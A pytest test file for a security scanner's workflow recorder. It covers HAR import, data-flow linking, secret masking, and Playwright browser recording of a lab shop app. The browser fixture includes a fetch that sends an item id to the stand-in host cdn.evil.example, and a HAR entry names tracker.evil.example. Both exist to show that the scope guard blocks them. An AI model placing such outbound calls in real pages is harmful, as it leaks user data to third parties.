"""Member A - Sprint 2: workflow recorder (state machine + data flow), HAR import, browser recording."""
import base64
import json

import pytest
from werkzeug.wrappers import Response

from warden.core.plugin import AssetOut
from warden.workflows.recorder import build_workflow, exchanges_from_har, path_template

from test_recon_part1 import make_ctx

B = "http://shop.lab"


def ex(method, path, body=None, resp=None, status=200, headers=None, sent=True, action=None):
    return {"method": method, "url": B + path, "req_headers": headers or {},
            "req_body": json.dumps(body).encode() if body is not None else None, "status": status,
            "resp_headers": {"content-type": "application/json"},
            "resp_body": json.dumps(resp).encode() if resp is not None else b"", "sent": sent, "action": action}


BASKET = {"data": {"id": 2, "Products": [{"id": 1, "name": "Apple Juice"}]}}
FLOW = [
    ex("GET", "/rest/user/whoami", resp={"user": {"email": "alice@lab"}}),
    ex("GET", "/main.js"),                                                     # static: dropped
    ex("GET", "/rest/basket/2", resp=BASKET, action="open the product list"),
    ex("GET", "/rest/user/whoami", resp={"user": {"email": "alice@lab"}}),     # same read, same state: collapsed
    ex("POST", "/api/BasketItems/", body={"ProductId": 1, "BasketId": 2, "quantity": 2},
       resp={"status": "success", "data": {"id": 7314, "quantity": 2}}, action="add to basket"),
    ex("GET", "/rest/basket/2", resp=BASKET),                                  # same read, NEW state: kept
    ex("PUT", "/api/BasketItems/7314", body={"quantity": 3}, resp={"data": {"id": 7314, "quantity": 3}}),
    ex("POST", "/rest/user/login", body={"email": "alice@lab", "password": "pw-secret"},
       resp={"authentication": {"token": "eyJhbGciOiJIUzI1NiJ9.abcdefgh.sig"}}, status=401),
    ex("POST", "/rest/basket/2/checkout", body={"couponData": "eyJhbGciOiJIUzI1NiJ9.abcdefgh.sig"},
       resp={"orderConfirmation": "a1b2-c3d4-e5f6"}),
]


def test_path_template():
    assert path_template("/api/BasketItems/7314") == "/api/BasketItems/{id}"
    assert path_template("/u/3fa85f64-5717-4562-b3fc-2c963f66afa6/x") == "/u/{id}/x"


def test_steps_states_and_collapsed_reads():
    wf = build_workflow("checkout", FLOW, B, role="user", account="alice")
    assert [f"{s['method']} {s['path_template']}" for s in wf["steps"]] == [
        "GET /rest/user/whoami", "GET /rest/basket/{id}", "POST /api/BasketItems/", "GET /rest/basket/{id}",
        "PUT /api/BasketItems/{id}", "POST /rest/user/login", "POST /rest/basket/{id}/checkout"]
    # 4 writes, but the failed login (401) does not change state -> S0..S3
    assert wf["writes"] == 4 and [s["id"] for s in wf["states"]] == ["S0", "S1", "S2", "S3"]
    assert wf["transitions"] == [{"from": "S0", "to": "S1", "step": 3}, {"from": "S1", "to": "S2", "step": 5},
                                 {"from": "S2", "to": "S3", "step": 7}]
    assert wf["steps"][2]["note"] == "add to basket" and wf["source"] == "recorded"
    assert wf["name"] == "checkout" and wf["account"] == "alice" and wf["end_state"] == "S3"


def test_data_flow_links():
    steps = build_workflow("checkout", FLOW, B)["steps"]
    post = steps[2]
    links = {(c["to"], c["from_step"], c["from"]) for c in post["consumes"]}
    assert ("body.BasketId", 2, "response.data.id") in links                       # basket id read in step 2
    assert ("body.ProductId", 2, "response.data.Products.0.id") in links           # product chosen from the list
    assert not any(c["to"] == "body.quantity" for c in post["consumes"])          # 2 == basket id: coincidence
    put = steps[4]
    assert put["consumes"][0] == {"from_step": 3, "from": "response.data.id", "to": "path.segment3", "kind": "id"}
    assert put["depends_on"] == [3]
    checkout = steps[6]
    # the token came from a FAILED login, but it was returned and reused: still a data-flow link
    assert any(c["to"] == "body.couponData" and c["from_step"] == 6 and c["kind"] == "token"
               for c in checkout["consumes"])


def test_short_id_coincidence_is_not_a_link():
    """/rest/basket/2 must not 'use' the id 2 of an unrelated /api/Quantitys record (seen live)."""
    flow = [ex("GET", "/api/Quantitys/", resp={"data": [{"id": 1, "quantity": 5}, {"id": 2, "quantity": 9}]}),
            ex("GET", "/rest/basket/2", resp=BASKET),
            ex("GET", "/api/BasketItems/77", resp={"data": {"id": 77}}),
            ex("GET", "/rest/basket/2/items", resp={})]
    flow[1]["resp_body"] = json.dumps({"data": {"id": 2, "Products": [{"BasketItem": {"id": 77}}]}}).encode()
    steps = build_workflow("reads", flow, B)["steps"]
    assert steps[1]["consumes"] == []                                              # coincidence rejected
    assert steps[2]["consumes"][0]["from"] == "response.data.Products.0.BasketItem.id"   # same resource name
    assert steps[3]["consumes"][0]["from"] == "response.data.id"                    # basket id from /rest/basket


def test_secrets_masked():
    wf = build_workflow("checkout", FLOW, B)
    login = wf["steps"][5]
    assert login["body_example"] == {"email": "alice@lab", "password": "***"}
    assert "pw-secret" not in json.dumps(wf)


def test_unsent_steps_do_not_change_state():
    flow = [ex("GET", "/rest/basket/2", resp=BASKET),
            ex("POST", "/api/BasketItems/", body={"BasketId": 2}, sent=False)]
    wf = build_workflow("safe mode", flow, B)
    assert wf["not_sent"] == 1 and len(wf["states"]) == 1 and wf["steps"][1]["consumes"]


def test_har_import_drops_out_of_scope_and_credentials(httpserver):
    ctx, t = make_ctx(httpserver.port)
    har = {"log": {"entries": [
        {"request": {"method": "POST", "url": t.base_url + "/books/v1",
                     "headers": [{"name": "Authorization", "value": "Bearer secret"},
                                 {"name": "Content-Type", "value": "application/json"}],
                     "postData": {"text": json.dumps({"book_title": "warden-book", "secret": "s3"})}},
         "response": {"status": 200, "headers": [{"name": "Set-Cookie", "value": "sid=abcdef123456; Path=/"}],
                      "content": {"text": base64.b64encode(json.dumps({"id": 98765}).encode()).decode(),
                                  "encoding": "base64"}}},
        {"request": {"method": "GET", "url": "https://tracker.evil.example/p"}, "response": {"status": 200}},
        {"request": {"method": "GET", "url": t.base_url + "/books/v1/98765", "headers": []},
         "response": {"status": 200, "content": {"text": "{}"}}},
    ]}}
    exchanges, dropped = exchanges_from_har(har, ctx.http.guard)
    assert dropped == ["GET https://tracker.evil.example/p"] and len(exchanges) == 2
    assert "Authorization" not in exchanges[0]["req_headers"]
    wf = build_workflow("add book", exchanges, t.base_url)
    assert wf["steps"][1]["consumes"][0]["from"] == "response.id"
    assert "s3" not in json.dumps(wf) and not httpserver.log                     # HAR import sends nothing


def test_workflow_asset_kind_accepted():
    assert AssetOut(kind="workflow", value="checkout (alice)", data={}).kind == "workflow"


# ------------------------------------------------------------------ live browser recording

pw = pytest.importorskip("playwright.sync_api")

APP = """<!doctype html><html><body>
<button id="create" onclick="fetch('/api/items', {method:'POST', headers:{'Content-Type':'application/json'},
  body: JSON.stringify({name:'x'})}).then(r => r.json()).then(d => { window.itemId = d.id; })">Create</button>
<button id="open" onclick="fetch('/api/items/' + window.itemId)">Open</button>
<button id="share" onclick="fetch('https://cdn.evil.example/share?id=' + window.itemId)">Share</button>
<script>fetch('/api/me')</script></body></html>"""


def _app(request):
    if request.path == "/":
        return Response(APP, content_type="text/html")
    if request.path == "/api/items" and request.method == "POST":
        return Response('{"id": 424242}', content_type="application/json")
    if request.path.startswith("/api/"):
        return Response('{"ok": true}', content_type="application/json")
    return Response("nf", status=404)


def _chromium_ok():
    try:
        with pw.sync_playwright() as p:
            p.chromium.launch(headless=True).close()
        return True
    except Exception:
        return False


@pytest.mark.skipif(not _chromium_ok(), reason="Chromium for Playwright not installed")
def test_browser_recording(httpserver, tmp_path, monkeypatch):
    from warden.plugins.recon.workflows import WorkflowRecorder, load_definitions
    httpserver.expect_request("").respond_with_handler(_app)
    ctx, t = make_ctx(httpserver.port)
    (tmp_path / "app.yaml").write_text(f"""
match: "localhost:{httpserver.port}"
workflows:
  - name: create then open
    actions:
      - {{click: "#create", note: "create an item"}}
      - {{click: "#open", note: "open it"}}
      - {{click: "#share", note: "third-party share (out of scope)"}}
""")
    (tmp_path / "other.yaml").write_text('match: "other:1"\nworkflows: [{name: nope}]\n')
    monkeypatch.setenv("WARDEN_WORKFLOWS_DIR", str(tmp_path))
    assert [d["name"] for d in load_definitions(t.base_url)] == ["create then open"]
    res = WorkflowRecorder().run(t, ctx)
    wf = next(a.data for a in res.assets if a.kind == "workflow")
    assert [f"{s['method']} {s['path_template']}" for s in wf["steps"]] == ["POST /api/items", "GET /api/items/{id}"]
    assert wf["steps"][1]["consumes"][0]["from"] == "response.id" and wf["steps"][1]["note"] == "open it"
    assert len(wf["states"]) == 2 and wf["account"] is None
    assert any("blocked by scope" in e for e in res.errors)                         # share call never left
    assert not any("evil.example" in (r.url or "") for r, _ in httpserver.log)
    assert any(a[3] is False and "cdn.evil.example" in a[2] for a in ctx.audit)
